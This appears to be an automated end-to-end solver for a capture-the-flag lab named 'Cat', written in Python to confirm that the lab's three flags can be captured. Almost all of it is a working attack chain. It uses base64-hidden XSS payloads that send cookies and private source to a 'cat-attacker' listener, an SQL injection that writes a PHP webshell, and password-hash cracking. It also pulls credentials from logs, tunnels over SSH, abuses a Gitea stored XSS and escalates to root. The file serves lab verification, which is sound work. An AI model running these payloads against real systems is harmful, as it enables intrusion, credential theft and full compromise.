#!/usr/bin/env python3
"""Player-side E2E for the one-container Cat lab."""
import base64
import hashlib
import os
import re
import socket
import subprocess
import threading
import time
from pathlib import Path
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, unquote_plus, urlparse

import pexpect
import requests

HOST = socket.gethostbyname(os.environ.get("TARGET_HOST", "cat-target"))
BASE = "http://" + HOST
EXPECTED = {
    "web": os.environ["EXPECTED_WEB_FLAG"],
    "user": os.environ["EXPECTED_USER_FLAG"],
    "root": os.environ["EXPECTED_ROOT_FLAG"],
}
XSS_USER = base64.b64decode("PHNjcmlwdD52YXIgaT1uZXcgSW1hZ2UoKTtpLnNyYz0naHR0cDovL2NhdC1hdHRhY2tlcjo4MDgwL2Nvb2tpZT9jPScrZW5jb2RlVVJJQ29tcG9uZW50KGRvY3VtZW50LmNvb2tpZSk7PC9zY3JpcHQ+").decode()
SQL_VALUE = base64.b64decode("bXVmZmlucycpOyBBVFRBQ0ggREFUQUJBU0UgJ3NoZWxsLnBocCcgQVMgZGI7IENSRUFURSBUQUJMRSBkYi5wd24gKHN0dWZmIHRleHQpOyBJTlNFUlQgSU5UTyBkYi5wd24gKHN0dWZmKSBWQUxVRVMgKCI8P3BocCBzeXN0ZW0oJF9HRVRbJ2NtZCddKTsgPz4iKTstLSAt").decode()
GITEA_HREF = base64.b64decode("amF2YXNjcmlwdDpmZXRjaCgnaHR0cDovL2xvY2FsaG9zdDozMDAwL2FkbWluaXN0cmF0b3IvRW1wbG95ZWUtbWFuYWdlbWVudC9yYXcvYnJhbmNoL21haW4vaW5kZXgucGhwJykudGhlbihyPT5yLnRleHQoKSkudGhlbih0PT5mZXRjaCgnaHR0cDovL2NhdC1hdHRhY2tlcjo4MDgwL2V4ZmlsP2RhdGE9JytlbmNvZGVVUklDb21wb25lbnQoYnRvYSh0KSkpKQ==").decode()
events = {}
lock = threading.Lock()


class Callback(BaseHTTPRequestHandler):
    def do_GET(self):
        parsed = urlparse(self.path)
        query = parse_qs(parsed.query)
        with lock:
            if parsed.path == "/cookie":
                events["cookie"] = query.get("c", [""])[0]
            elif parsed.path == "/exfil":
                events["exfil"] = query.get("data", [""])[0]
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Content-Length", "0")
        self.end_headers()

    def log_message(self, *_args):
        pass


def event(name):
    with lock:
        return events.get(name, "")


def wait_for(predicate, label, timeout=120):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if predicate():
            return
        time.sleep(1)
    raise RuntimeError("timeout waiting for " + label)


def ssh(user, password, command):
    result = subprocess.run([
        "sshpass", "-p", password, "ssh",
        "-o", "StrictHostKeyChecking=no",
        "-o", "UserKnownHostsFile=/dev/null",
        "-o", "LogLevel=ERROR",
        "-o", "PreferredAuthentications=password",
        "-o", "PubkeyAuthentication=no",
        user + "@" + HOST, command,
    ], capture_output=True, text=True, timeout=30)
    if result.returncode:
        raise RuntimeError("SSH failed for " + user + ": " + result.stderr[-800:])
    return result.stdout


def wait_port(port):
    wait_for(lambda: _port_open(port), "local forwarded port " + str(port), 35)


def _port_open(port):
    try:
        with socket.create_connection(("127.0.0.1", port), timeout=1):
            return True
    except OSError:
        return False


def main():
    callback = ThreadingHTTPServer(("0.0.0.0", 8080), Callback)
    threading.Thread(target=callback.serve_forever, daemon=True).start()
    tunnel = None
    try:
        player = requests.Session()
        reg = player.get(BASE + "/join.php", params={
            "username": XSS_USER,
            "email": "cat-e2e@trytopwn.test",
            "password": "CatEntry-E2E!",
            "registerForm": "Register",
        }, timeout=20)
        if "Registration successful!" not in reg.text:
            raise RuntimeError("registration did not complete")
        login = player.get(BASE + "/join.php", params={
            "loginUsername": XSS_USER,
            "loginPassword": "CatEntry-E2E!",
            "loginForm": "Login",
        }, allow_redirects=True, timeout=20)
        if login.status_code != 200:
            raise RuntimeError("login failed")
        with open("/opt/cat-tests/cat1.jpg", "rb") as photo:
            submit = player.post(BASE + "/contest.php", data={
                "cat_name": "Mittens",
                "age": "3",
                "birthdate": "2021-01-01",
                "weight": "4.20",
            }, files={"cat_photo": ("cat1.jpg", photo, "image/jpeg")}, timeout=20)
        if "Cat has been successfully sent for inspection." not in submit.text:
            raise RuntimeError("cat photo submission failed")
        print("PASS: registration, GET login and cat submission")

        wait_for(lambda: "PHPSESSID=" in event("cookie"), "cat reviewer callback")
        cookie = re.search(r"PHPSESSID=([^; ]+)", event("cookie")).group(1)
        admin = requests.Session()
        admin.cookies.set("PHPSESSID", cookie)
        page = admin.get(BASE + "/admin.php", timeout=20)
        if "My Cats" not in page.text:
            raise RuntimeError("reviewer session did not reach admin.php")
        ids = re.findall(r"view_cat\.php\?cat_id=(\d+)", page.text)
        if not ids:
            raise RuntimeError("submitted cat missing from review queue")
        accepted = admin.post(BASE + "/accept_cat.php", data={
            "catId": ids[0],
            "catName": SQL_VALUE,
        }, timeout=20)
        if accepted.status_code != 200:
            raise RuntimeError("acceptance endpoint rejected the submitted review")
        shell = BASE + "/shell.php"
        who = requests.get(shell, params={"cmd": "id"}, timeout=20)
        if "www-data" not in who.text:
            raise RuntimeError("relative SQLite write did not create an executable webshell")
        web = requests.get(shell, params={"cmd": "cat /var/www/flags/web.txt"}, timeout=20).text
        if EXPECTED["web"] not in web:
            raise RuntimeError("Web Flag mismatch")
        print("PASS: stored XSS, admin session, SQLite file write and Web Flag")

        hash_output = requests.get(shell, params={
            "cmd": "sqlite3 -noheader /databases/cat.db \"SELECT 'ROSA_HASH=' || password FROM users WHERE username='rosa';\" 2>&1"
        }, timeout=20).text
        hashes = re.findall(r"(?i)ROSA_HASH=([a-f0-9]{32})", hash_output)
        if not hashes:
            raise RuntimeError("SQLite response did not contain Rosa's marked password hash: " + repr(hash_output[:300]))
        candidates = [value.strip() for value in Path("/opt/cat-tests/cat-passwords.txt").read_text().splitlines() if value.strip()]
        rosa_password = None
        for rosa_hash in hashes:
            for candidate in candidates:
                if hashlib.md5(candidate.encode()).hexdigest() == rosa_hash:
                    rosa_password = candidate
                    break
            if rosa_password:
                break
        if not rosa_password:
            raise RuntimeError("Rosa's SQLite hash was not recovered with the supplied offline wordlist")
        rosa_identity = ssh("rosa", rosa_password, "id")
        if "adm" not in rosa_identity:
            raise RuntimeError("recovered Rosa account is not in adm")
        log_output = ssh("rosa", rosa_password, "grep -F 'loginUsername=axel&' /var/log/apache2/access.log")
        logged_passwords = re.findall(r"loginUsername=axel&loginPassword=([^&\s]+)", log_output)
        if not logged_passwords:
            raise RuntimeError("Apache access log did not disclose a loginPassword parameter")
        axel_password = unquote_plus(logged_passwords[-1])
        if not axel_password:
            raise RuntimeError("Axel's logged password was empty")
        user = ssh("axel", axel_password, "cat /home/axel/user.txt").strip()
        if user != EXPECTED["user"]:
            raise RuntimeError("User Flag mismatch")
        print("PASS: rosa SSH/adm, Apache log disclosure, Axel SSH and User Flag")

        tunnel = subprocess.Popen([
            "sshpass", "-p", axel_password, "ssh", "-N",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "LogLevel=ERROR",
            "-o", "ExitOnForwardFailure=yes",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "-L", "3000:127.0.0.1:3000",
            "axel@" + HOST,
        ], stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        wait_port(3000)

        description = '<a href="' + GITEA_HREF + '">Click me!</a>'
        gitea = requests.Session()
        gitea.auth = ("axel", axel_password)
        created = gitea.post("http://127.0.0.1:3000/api/v1/user/repos", json={
            "name": "POC",
            "description": description,
            "private": False,
            "auto_init": True,
            "default_branch": "main",
        }, timeout=25)
        if created.status_code != 201:
            raise RuntimeError("Gitea repository creation failed: " + created.text[:500])

        mail_body = base64.b64encode(
            b"From: axel@localhost\nSubject: New project\n\nPlease review this repository: http://localhost:3000/axel/POC\n"
        ).decode()
        ssh("axel", axel_password, "printf '%s' '" + mail_body + "' | base64 -d | /usr/sbin/sendmail jobert@localhost")
        print("PASS: SSH local forwarding, Gitea repository and local sendmail delivery")

        wait_for(lambda: bool(event("exfil")), "private Employee Management source callback", 150)
        source = base64.b64decode(event("exfil")).decode("utf-8", "replace")
        root_password = re.search(r"\$valid_password\s*=\s*'([^']+)'", source)
        if not root_password:
            raise RuntimeError("Gitea reviewer did not retrieve the private index.php")
        child = pexpect.spawn("sshpass", [
            "-p", axel_password, "ssh", "-tt",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "LogLevel=ERROR",
            "-o", "PreferredAuthentications=password",
            "-o", "PubkeyAuthentication=no",
            "axel@" + HOST, "su -",
        ], encoding="utf-8", timeout=35)
        child.expect(r"Password:")
        child.sendline(root_password.group(1))
        child.sendline("id -u")
        child.expect(r"(?m)^0\r?$")
        child.sendline("cat /root/root.txt")
        child.expect(r"TTP\{[a-z2-7]{16}\}")
        root_flag = child.match.group(0)
        child.sendline("exit")
        child.close(force=True)
        if root_flag != EXPECTED["root"]:
            raise RuntimeError("Root Flag mismatch")
        print("PASS: Gitea 1.22.0 stored XSS, private source recovery, root password reuse and Root Flag")
        print("PASS: all three Flags match the immutable release manifest")

    finally:
        if tunnel is not None:
            tunnel.terminate()
            try:
                tunnel.wait(timeout=5)
            except subprocess.TimeoutExpired:
                tunnel.kill()
        callback.shutdown()
        callback.server_close()


if __name__ == "__main__":
    main()
